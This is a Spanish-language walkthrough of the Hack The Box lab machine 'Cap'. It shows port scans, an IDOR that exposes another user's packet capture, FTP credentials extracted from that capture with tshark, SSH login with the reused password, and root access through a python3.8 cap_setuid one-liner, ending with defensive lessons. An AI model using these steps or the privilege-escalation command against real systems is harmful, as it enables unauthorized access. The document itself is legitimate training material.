---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Fácil
VectorInicial: IDOR en descarga de capturas de red → credenciales FTP en claro
ServicioInicial: HTTP (Security Dashboard, Gunicorn/Flask)
PuertoInicial: 80
Credenciales:
  - nathan: Buck3tH4TF0RM3!
Usuarios:
  - nathan
  - root
Privesc: Linux capability cap_setuid sobre /usr/bin/python3.8
Tecnicas:
  - Enumeración de puertos y servicios
  - IDOR (Insecure Direct Object Reference)
  - Análisis de capturas de red (pcap) con tshark
  - Extracción de credenciales en tráfico FTP en claro
  - Reutilización de credenciales para SSH
  - Escalada de privilegios vía Linux capabilities
Herramientas:
  - nmap
  - curl
  - tshark
  - python3 / paramiko
Fecha: 2026-08-22
---
<img width="300" height="300" alt="Cap" src="img/cap.png" />

Arrancamos con el escaneo de puertos habitual sobre el objetivo.

```bash
 nmap -p- --min-rate 3000 -T4 -Pn 10.129.104.176

PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

```bash
 nmap -p21,22,80 -sC -sV -Pn 10.129.104.176

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
```

Tres puertos: **FTP**, **SSH** y un panel web llamado *Security Dashboard* corriendo sobre **Gunicorn** (típico de una app Flask/Python). Probamos primero acceso anónimo a FTP, sin suerte.

```bash
 curl -s -u anonymous:anonymous ftp://10.129.104.176/
# login denegado
```

Pasamos a la web. Sin necesidad de login, ya muestra un dashboard a nombre de "Nathan" con un menú lateral:

```bash
 curl -s http://10.129.104.176/ | grep href=\"/
<li><a href="/">Dashboard</a></li>
<li><a href="/capture">Security Snapshot (5 Second PCAP + Analysis)</a></li>
<li><a href="/ip">IP Config</a></li>
<li><a href="/netstat">Network Status</a></li>
```

`/ip` muestra la salida cruda de `ifconfig` y `/netstat` la de `netstat`, ambos ejecutados en el propio servidor y volcados sin más al HTML — ya es una pista de que el backend simplemente lanza comandos del sistema y renderiza su salida. Pero lo interesante es `/capture`: **"Security Snapshot (5 Second PCAP + Analysis)"**. Al visitarlo, dispara una captura de tráfico de 5 segundos con `tcpdump` y redirige a una página de resultados.

```bash
 curl -s -i http://10.129.104.176/capture
HTTP/1.1 302 FOUND
Location: http://10.129.104.176/data/1
```

La página `/data/1` incluye un botón de descarga que apunta a `/download/1`:

```bash
 curl -s http://10.129.104.176/data/1 | grep -i download
<button class="btn btn-info" onclick="location.href='/download/1'">Download</button>
```

Aquí está el fallo: **nada ata el identificador de la captura a la sesión que la generó**. Si la mía es la `1`, ¿qué hay en la `0`? Probamos directamente.

```bash
 curl -s -o dl_0.pcap -w "HTTP:%{http_code} size:%{size_download} type:%{content_type}\n" http://10.129.104.176/download/0
HTTP:200 size:9935 type:application/vnd.tcpdump.pcap

 file dl_0.pcap
dl_0.pcap: pcap capture file, microsecond ts (little-endian) - version 2.4
```

**IDOR confirmado**: la captura `0` —generada antes de que nosotros tocáramos nada, probablemente por el propio administrador probando el panel— es perfectamente descargable. La analizamos con `tshark`.

```bash
 tshark -r dl_0.pcap -q -z io,phs

frame                                    frames:72 bytes:8759
  sll                                    frames:72 bytes:8759
    ip                                   frames:72 bytes:8759
      tcp                                frames:72 bytes:8759
        http                             frames:6 bytes:4184
        ftp                              frames:25 bytes:2017
```

Hay una sesión **FTP** completa dentro del pcap. Extraemos los comandos:

```bash
 tshark -r dl_0.pcap -Y ftp -T fields -e ftp.request.command -e ftp.request.arg

USER    nathan
PASS    Buck3tH4TF0RM3!
RETR    notes.txt
```

Credenciales en claro: **`nathan : Buck3tH4TF0RM3!`**. Dado que el propio dashboard ya mostraba "Nathan" como usuario, probamos directamente por SSH.

```bash
 ssh nathan@10.129.104.176
Password: Buck3tH4TF0RM3!

nathan@cap:~$ id
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
nathan@cap:~$ cat user.txt
[flag omitida]
```

Con el usuario dentro, tocaba buscar el vector de escalada. `sudo -l` no dio nada (pide tty/contraseña que no tenemos), así que fuimos directos a las **Linux capabilities**, dado que el nombre de la máquina ya es una pista bastante directa.

```bash
nathan@cap:~$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

Ahí está: **`/usr/bin/python3.8` tiene `cap_setuid+eip`**. Esa capability permite a un binario cambiar su UID efectivo a voluntad sin ser root ni pasar por `sudo` — exactamente lo que hace falta para saltar de `nathan` a `root` en una sola línea.

```bash
nathan@cap:~$ python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@cap:~# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
root@cap:~# cat /root/root.txt
[flag omitida]
```

Root conseguido sin exploits externos, solo con una capability mal asignada a un intérprete de Python.

**Reflexión:** dos fallos muy distintos encadenados de forma muy limpia. El primero es un IDOR de manual — cualquier objeto referenciado por un ID numérico incremental (capturas, informes, tickets, facturas...) necesita comprobar que pertenece a quien lo pide, no solo que el ID exista. El segundo es un recordatorio de que las *capabilities* de Linux son, en la práctica, una forma de SUID más granular pero igual de peligrosa si se asignan sin pensar: dar `cap_setuid` a un intérprete de propósito general como `python3.8` equivale a dejar una puerta trasera a root para cualquiera que pueda ejecutar código en esa máquina.
